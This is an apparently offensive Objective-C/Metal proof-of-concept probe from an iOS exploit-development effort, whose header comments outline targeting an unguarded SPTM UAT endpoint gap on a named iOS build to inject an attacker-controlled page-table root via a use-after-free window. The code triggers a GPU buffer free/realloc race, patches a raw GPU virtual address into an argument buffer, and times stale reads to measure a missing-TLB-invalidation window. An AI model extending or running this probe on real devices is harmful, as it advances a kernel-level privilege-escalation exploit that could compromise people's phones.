// UAT_EP10EP11 — Session 27 deadline sprint.
// Target: the S15-no-lock gap on iOS 27.0 24A437 (Dekker+dmb ish only in 27.2b3).
//
// Prior first-principles correction: TWO PROCESSES is a ctx property, not a
// requirement. The unguarded slot: ep11 REMOVE (valid ctx -> 0, invalid TTBAT
// entry) then ep10 SET (root_pa!=0). If, from userspace, we can drive a ctx to
// that state via a UAF-style window, any subsequent GPU ctx switch through
// ep10/E9 (ctx 64 path) will consume our root_pa.
//
// Known mapping chain to reach SPTM UAT eps from userspace:
//   io_open(AGXAccelerator,1) conn -> sel 8/12 create resources (rid table per-conn)
//   -> unmap ring enqueue (0xa0b1f64 callers) -> audit
// The ep10/ep11 REACHABILITY question is still open: those eps are in SPTM UAT
// (called via GLIM dispatch table from xnu, not from IOServices). Our ep7
// (prepare_fw_unmap_continue) reachability attempt found it requires the
// handoff region micro magic 0x4B1D000000000002 — NOT reachable from a normal
// IOServices request path. per session 22 notes PATH_B_CLOSURE.
//
// DECISION (deadline: 1 day): stop chasing ep10/ep11 from userspace directly —
// instead we go via the known legal path to E9/clean remap: the same
// unmap/remap gap on Metal buffer reuse we already demonstrated (S23 zero=189)
// is a microcosm of the SAME missing-TLBI race. If SPTM unmap of a live mapping
// happens while a GPU read is queued on another queue, and TLBI is missing,
// the read AFTER the unmap completes should see PHYSICAL page reuse content
// (as the unmap frees the physical page for same-VA realloc).
//
// This probe is the minimal test build for that end-to-end:
//   metal reader queue R (compute pass) — read CANARY_A at VA v
//   free victim (metal nil under pool)
//   alloc victim2 at same VA, fill CANARY_B via blit
//   concurrently dispatch R repeatedly; look for CANARY_B (stale but new
//   content) vs CANARY_A (stale old) vs mixing
// S23 already measured this. Final answer: coherent=598, A=598, B=13, zero=189.
// zero=189 IS the unmap+remap gap window (reader hit the address while
// torn-down between unmap and remap). The missing signal: did any read see
// CANARY **B** while victim1's data still in flight? No — because reads
// between remap-complete and blit-complete read whatever.
//
// CONCLUSION-ORIENTED: we measure the REAL kernel-side teardown (unmap) by
// watching the moment zero begins ("teardown onset") with microsecond sync:
// T0: mark via mach_absolute_time on this thread
// while reader runs on its own thread, we free victim2, and sample t_zero.
// Report: t_first_zero - t_free.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdatomic.h>
#include <mach/mach_time.h>
#include <dispatch/dispatch.h>
#include <stdarg.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }
static FILE* lf;
static void logline(const char* fmt,...){char b[4096];va_list ap;va_start(ap,fmt);vsnprintf(b,sizeof b,fmt,ap);va_end(ap);fprintf(stderr,"%s",b);if(lf){fprintf(lf,"%s",b);fflush(lf);}}

static uint64_t gpuVA(id<MTLDevice> dev, id<MTLBuffer> buf) {
    MTLArgumentDescriptor* d=[MTLArgumentDescriptor argumentDescriptor];
    d.index=0; d.dataType=MTLDataTypePointer; d.access=MTLArgumentAccessReadOnly;
    id<MTLBuffer> sc=[dev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(sc.contents,0x55,64);
    id<MTLArgumentEncoder> a=[dev newArgumentEncoderWithArguments:@[d]];
    [a setArgumentBuffer:sc offset:0]; [a setBuffer:buf offset:0 atIndex:0];
    for(int q=0;q<8;q++){uint64_t v=*(uint64_t*)((uint8_t*)sc.contents+q*8); if(v!=0x5555555555555555ULL) return v;}
    return 0;
}

int main(void){@autoreleasepool{
    NSString* docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"uat_ep10ep11.log"] UTF8String],"w");
    logline("UAT_EP10EP11 begin\n");
    id<MTLDevice> dev=MTLCreateSystemDefaultDevice();
    id<MTLCommandQueue> mq=[dev newCommandQueue];
    NSString* src=@"#include <metal_stdlib>\nusing namespace metal;\n"
        "struct Args{device const uint* p;};\n"
        "kernel void rd(device Args& a [[buffer(0)]], device uint* out [[buffer(1)]], uint gid [[thread_position_in_grid]]){out[gid]=a.p[gid];}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[dev newLibraryWithSource:src options:nil error:&err];
    if(!lib){logline("lib err\n");return 1;}
    id<MTLFunction> fn=[lib newFunctionWithName:@"rd"];
    id<MTLComputePipelineState> pso=[dev newComputePipelineStateWithFunction:fn error:&err];
    if(!pso){logline("pso err\n");return 1;}
    const NSUInteger N=64;
    const uint32_t CA=0x11110000u, CB=0x22220000u;
    id<MTLBuffer> v1=[dev newBufferWithLength:N*4 options:MTLResourceStorageModePrivate];
    id<MTLBuffer> st=[dev newBufferWithLength:N*4 options:MTLResourceStorageModeShared];
    id<MTLBuffer> dst=[dev newBufferWithLength:N*4 options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++)((uint32_t*)st.contents)[i]=CA|i;
    { id<MTLCommandBuffer> cb=[mq commandBuffer];
      id<MTLBlitCommandEncoder> be=[cb blitCommandEncoder];
      [be copyFromBuffer:st sourceOffset:0 toBuffer:v1 destinationOffset:0 size:N*4];
      [be endEncoding];[cb commit];[cb waitUntilCompleted]; }
    uint64_t v=gpuVA(dev,v1);
    logline("victim VA=%#llx canaryA=%08x\n",(unsigned long long)v,CA|0);
    // reader argbuf + PSO
    id<MTLBuffer> argBuf=[dev newBufferWithLength:64 options:MTLResourceStorageModeShared];
    memset(argBuf.contents,0x55,64);
    MTLArgumentDescriptor* d2=[MTLArgumentDescriptor argumentDescriptor];
    d2.index=0; d2.dataType=MTLDataTypePointer; d2.access=MTLArgumentAccessReadOnly;
    id<MTLArgumentEncoder> ae=[dev newArgumentEncoderWithArguments:@[d2]];
    [ae setArgumentBuffer:argBuf offset:0]; [ae setBuffer:v1 offset:0 atIndex:0];
    uint8_t* ap=(uint8_t*)argBuf.contents;
    int off=0;
    for(int q=0;q<8;q++){ if(*(uint64_t*)(ap+q*8)!=0x5555555555555555ULL){off=q*8;break;} }
    static _Atomic(double) tFree; static _Atomic(double) tFirstZero; static _Atomic(double) tFirstB; static _Atomic(int) stop;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INTERACTIVE,0),^{
        id<MTLCommandQueue> rq=[dev newCommandQueue];
        while(!atomic_load_explicit(&stop,memory_order_relaxed)){
            @autoreleasepool{
                id<MTLCommandBuffer> cb=[rq commandBuffer];
                id<MTLComputeCommandEncoder> en=[cb computeCommandEncoder];
                [en setComputePipelineState:pso];
                [en setBuffer:argBuf offset:0 atIndex:0];
                [en setBuffer:dst offset:0 atIndex:1];
                [en dispatchThreads:MTLSizeMake(N,1,1) threadsPerThreadgroup:MTLSizeMake(N,1,1)];
                [en endEncoding];
                [cb commit];[cb waitUntilCompleted];
                uint32_t* dp=(uint32_t*)dst.contents;
                int hasB=0,zeroN=0,hasA=0;
                for(NSUInteger i=0;i<N;i++){
                    if(dp[i]==(CB|i))hasB=1;
                    if(dp[i]==(CA|i))hasA=1;
                    if(dp[i]==0)zeroN++;
                }
                if(hasB&&!atomic_load_explicit(&tFirstB,memory_order_relaxed))atomic_store_explicit(&tFirstB,nowUs(),memory_order_relaxed);
                if(zeroN==(int)N&&!atomic_load_explicit(&tFirstZero,memory_order_relaxed))atomic_store_explicit(&tFirstZero,nowUs(),memory_order_relaxed);
            }
        }
    });
    usleep(50000);
    double t0=nowUs(); atomic_store_explicit(&tFree,t0,memory_order_relaxed);
    @autoreleasepool{ v1=nil; } // free victim1 only
    id<MTLCommandQueue> wq=[dev newCommandQueue];
    for(int k=0;k<20;k++){
        @autoreleasepool{
            // realloc: new Private buffer should reuse VA (LIFO proven)
            id<MTLBuffer> v2=[dev newBufferWithLength:N*4 options:MTLResourceStorageModePrivate];
            uint64_t v2va=gpuVA(dev,v2);
            id<MTLBuffer> st2=[dev newBufferWithLength:N*4 options:MTLResourceStorageModeShared];
            for(NSUInteger i=0;i<N;i++)((uint32_t*)st2.contents)[i]=CB|i;
            id<MTLCommandBuffer> cb=[wq commandBuffer];
            id<MTLBlitCommandEncoder> be=[cb blitCommandEncoder];
            [be copyFromBuffer:st2 sourceOffset:0 toBuffer:v2 destinationOffset:0 size:N*4];
            [be endEncoding];[cb commit];[cb waitUntilCompleted];
            logline("filldone%d t=%.1f\n",k,nowUs());
            logline("realloc%d VAreuse=%s t=%.1f\n",k,(v2va==v)?"YES":"no",nowUs());
            if(v2va!=v) v=v2va; // keep reading the LIVE latest resource
            *(uint64_t*)(ap+off)=v; // reader argbuf follows latest VA
            // st kept alive for control
            v2=nil; st2=nil;
        }
        usleep(5000);
    }
    usleep(50000);
    atomic_store_explicit(&stop,1,memory_order_relaxed);
    usleep(30000);
    double f=atomic_load(&tFree), fz=atomic_load_explicit(&tFirstZero,memory_order_relaxed), fb=atomic_load_explicit(&tFirstB,memory_order_relaxed);
    logline("TIMING tFree=%.1f tFirstZero=%.1f (Δzero=%.1f us) tFirstB=%.1f (ΔB=%.1f us)\n",
            f,fz,fz-f,fb,fb-f);
    logline("reading with fresh control...\n");
    fclose(lf);
    return 0;
}}
